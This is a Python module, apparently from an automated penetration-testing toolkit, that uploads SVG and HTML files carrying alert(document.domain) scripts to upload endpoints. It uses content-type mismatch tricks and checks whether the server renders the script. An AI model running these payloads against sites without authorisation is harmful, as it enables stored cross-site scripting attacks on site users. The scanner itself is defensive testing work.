"""File upload XSS — SVG, HTML, and metadata-based XSS via file upload endpoints."""

from __future__ import annotations

import re
from dataclasses import dataclass
from urllib.parse import urljoin

import httpx

try:
    from agents.own_payload import PayloadTester, live_count, mark, renders
except ModuleNotFoundError:  # run with agents/ itself on the path
    from own_payload import PayloadTester, live_count, mark, renders


# SVG payloads (rendered directly by browser as HTML when served with image/svg+xml or text/html)
SVG_PAYLOADS = {
    "svg_script": b"""\
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg">
  <script>alert(document.domain)</script>
</svg>""",

    "svg_onload": b"""\
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
  <circle cx="50" cy="50" r="40"/>
</svg>""",

}

# HTML file XSS (when server allows .html/.htm uploads or serves with text/html)
HTML_PAYLOADS = {
    "html_basic": b"<script>alert(document.domain)</script>",
    "html_full": b"""\
<!DOCTYPE html>
<html>
<head><title>XSS</title></head>
<body onload="alert(document.domain)">
<h1>XSS</h1>
</body>
</html>""",
}

# Content-Type bypass tricks — mismatch to trigger browser sniffing
CONTENT_TYPE_TRICKS = [
    ("image/png", "xss.svg"),           # CT mismatch — browser may sniff
    ("text/html", "xss.svg"),
    ("image/jpeg", "xss.html"),         # renamed extension
]


@dataclass
class FileUploadFinding:
    type: str = "file_upload_xss"
    upload_url: str = ""
    served_url: str = ""
    filename: str = ""
    content_type: str = ""
    technique: str = ""
    served_content_type: str = ""
    xss_triggered: bool = False
    evidence: str = ""
    severity: str = "P1"


class FileUploadXSS(PayloadTester):
    """Tests file upload endpoints for XSS via SVG, HTML, and content-type tricks."""

    def __init__(self, session: httpx.Client | None = None):
        self.session = session or httpx.Client(timeout=30, follow_redirects=True)

    def scan(self, upload_url: str, file_param: str = "file",
             extra_fields: dict | None = None) -> list[FileUploadFinding]:
        findings: list[FileUploadFinding] = []
        extra_fields = extra_fields or {}

        for technique, content in SVG_PAYLOADS.items():
            f = self._upload_and_check(
                upload_url, file_param, extra_fields,
                filename="test.svg", content=content,
                content_type="image/svg+xml", technique=technique,
            )
            if f:
                findings.append(f)

        for technique, content in HTML_PAYLOADS.items():
            f = self._upload_and_check(
                upload_url, file_param, extra_fields,
                filename="test.html", content=content,
                content_type="text/html", technique=technique,
            )
            if f:
                findings.append(f)

        # Content-type confusion test with SVG
        for ct, filename in CONTENT_TYPE_TRICKS:
            f = self._upload_and_check(
                upload_url, file_param, extra_fields,
                filename=filename, content=SVG_PAYLOADS["svg_script"],
                content_type=ct, technique=f"ct_confusion_{ct.replace('/', '_')}",
            )
            if f:
                findings.append(f)

        return findings

    def check_served_url(self, url: str, uploaded: str) -> tuple[bool, str]:
        """Check if this URL serves the script in ``uploaded`` as a page a browser would run."""
        try:
            resp = self.paced("get", url)
        except Exception as exc:
            self.not_tested(f"uploaded file at {url}", exc)
            return False, ""
        ct = resp.headers.get("content-type", "")
        return bool(ct) and renders(resp) and live_count(resp.text, uploaded) > 0, ct

    def _upload_and_check(
        self, upload_url: str, file_param: str, extra_fields: dict,
        filename: str, content: bytes, content_type: str, technique: str,
    ) -> FileUploadFinding | None:
        uploaded = mark(content.decode())
        files = {file_param: (filename, uploaded.encode(), content_type)}
        try:
            resp = self.paced("post", upload_url, files=files, data=extra_fields)
        except Exception as exc:
            self.not_tested(f"{technique} upload of {filename}", exc)
            return None
        if resp.status_code >= 400:
            return None
        served_url = self._extract_served_url(resp.text, resp.headers)
        if not served_url:
            self.not_tested(f"{technique} upload of {filename}", "accepted, but the reply names no URL to read it back from")
            return None
        served_url = urljoin(upload_url, served_url)
        triggered, served_ct = self.check_served_url(served_url, uploaded)
        if triggered:
            return FileUploadFinding(
                upload_url=upload_url, served_url=served_url,
                filename=filename, content_type=content_type,
                technique=technique, served_content_type=served_ct,
                xss_triggered=True, evidence=resp.text[:200],
            )
        return None

    def _extract_served_url(self, body: str, headers) -> str:
        m = re.search(r'"(https?://[^"]+\.(svg|html|xml|htm))"', body)
        if m:
            return m.group(1)
        loc = headers.get("location", "")
        return loc if loc else ""
